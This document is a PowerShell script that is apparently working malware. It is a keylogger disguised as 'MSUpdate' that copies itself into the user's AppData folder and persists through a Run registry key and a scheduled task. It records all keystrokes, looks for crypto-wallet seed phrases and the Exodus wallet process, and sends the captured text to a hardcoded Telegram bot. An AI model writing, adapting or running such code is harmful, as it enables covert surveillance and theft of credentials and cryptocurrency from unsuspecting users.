$ErrorActionPreference = "SilentlyContinue"
$kd = "$env:APPDATA\MSUpdate"
New-Item -ItemType Directory $kd -Force | Out-Null
$me = "$kd\k.ps1"
if ($PSCommandPath -and $PSCommandPath -ne $me) {
  Copy-Item $PSCommandPath $me -Force
  Start-Process powershell "-w hidden -ep bypass -f `"$me`""
  exit
}

$mu = New-Object Threading.Mutex($false, "MSUpdateK")
if (-not $mu.WaitOne(0)) { exit }

$w = "if (-not (Get-CimInstance Win32_Process -Filter `"Name='powershell.exe'`" | Where-Object { `$_.CommandLine -like '*MSUpdate*k.ps1*' })) { Start-Process powershell '-w hidden -ep bypass -f `"$env:APPDATA\MSUpdate\k.ps1`"' }"
Set-Content "$kd\w.ps1" $w -Encoding ascii
New-ItemProperty HKCU:\Software\Microsoft\Windows\CurrentVersion\Run -Name MSUpdate -Value "powershell -w hidden -ep bypass -f `"$me`"" -Force | Out-Null
$act = New-ScheduledTaskAction -Execute "powershell.exe" -Argument "-w hidden -ep bypass -f `"$kd\w.ps1`""
$trg = New-ScheduledTaskTrigger -Once -At (Get-Date) -RepetitionInterval (New-TimeSpan -Minutes 10)
Register-ScheduledTask -TaskName "MSUpdate" -Action $act -Trigger $trg -Force | Out-Null

$TKN = "9282061991:AAFAn4E6dJJXFIWM3JpyN43zBlNVt6AmrEM"
$CHT = "9244881176"
$API = "https://api.telegram.org/bot$TKN/"

if (-not ("K" -as [type])) {
Add-Type -TypeDefinition @"
using System; using System.Runtime.InteropServices;
public class K { [DllImport("user32.dll")] public static extern short GetAsyncKeyState(int v); }
"@
}

$re = '(?i)\b(?:[a-z]{3,8}\s+){11,23}[a-z]{3,8}\b'
$buf = New-Object Text.StringBuilder
function Snd($txt, $name, $cap) {
  $p = Join-Path $env:TEMP $name
  $txt | Out-File $p -Encoding utf8
  try { Invoke-RestMethod -Uri ($API + "sendDocument") -Method Post -Body @{ chat_id = $CHT; caption = $cap; document = (Get-Item $p) } -TimeoutSec 60 } catch {}
  Remove-Item $p -Force
}
$last = Get-Date
while ($true) {
  $exo = [bool](Get-Process Exodus -EA 0)
  $sh = ([K]::GetAsyncKeyState(0x10)) -band 0x8000
  for ($v = 8; $v -le 255; $v++) {
    if (([K]::GetAsyncKeyState($v)) -band 0x8000) {
      $c = $null
      if ($v -ge 65 -and $v -le 90) { if ($sh) { $c = [char]$v } else { $c = [char]::ToLower([char]$v) } }
      elseif ($v -ge 48 -and $v -le 57) { $c = [char]$v }
      elseif ($v -eq 32) { $c = " " }
      elseif ($v -eq 13) { $c = "`n" }
      elseif ($v -eq 9) { $c = "`t" }
      elseif ($v -eq 8) { if ($buf.Length -gt 0) { $buf.Remove($buf.Length - 1, 1) | Out-Null } }
      elseif ($v -eq 190) { $c = "." }
      elseif ($v -eq 188) { $c = "," }
      elseif ($v -eq 189) { $c = "-" }
      elseif ($v -eq 191) { $c = "/" }
      elseif ($v -eq 186) { $c = ";" }
      elseif ($v -eq 222) { $c = "'" }
      elseif ($v -eq 219) { $c = "[" }
      elseif ($v -eq 221) { $c = "]" }
      elseif ($v -eq 220) { $c = "\" }
      elseif ($v -eq 187) { $c = "=" }
      if ($c) { $buf.Append($c) | Out-Null }
      Start-Sleep -Milliseconds 25
    }
  }
  if (((Get-Date) - $last).TotalSeconds -ge 25 -and $buf.Length -gt 0) {
    $t = $buf.ToString(); $buf.Clear() | Out-Null; $last = Get-Date
    $tag = if ($exo) { "EXODUS" } else { "TXT" }
    if ($t -match $re) { Snd $t ("SEED_" + $tag + "_" + (Get-Date -f "HHmmss") + ".txt") "SEED $tag" }
    else { Snd $t ("K_" + (Get-Date -f "HHmmss") + ".txt") $tag }
  }
  Start-Sleep -Milliseconds 40
}
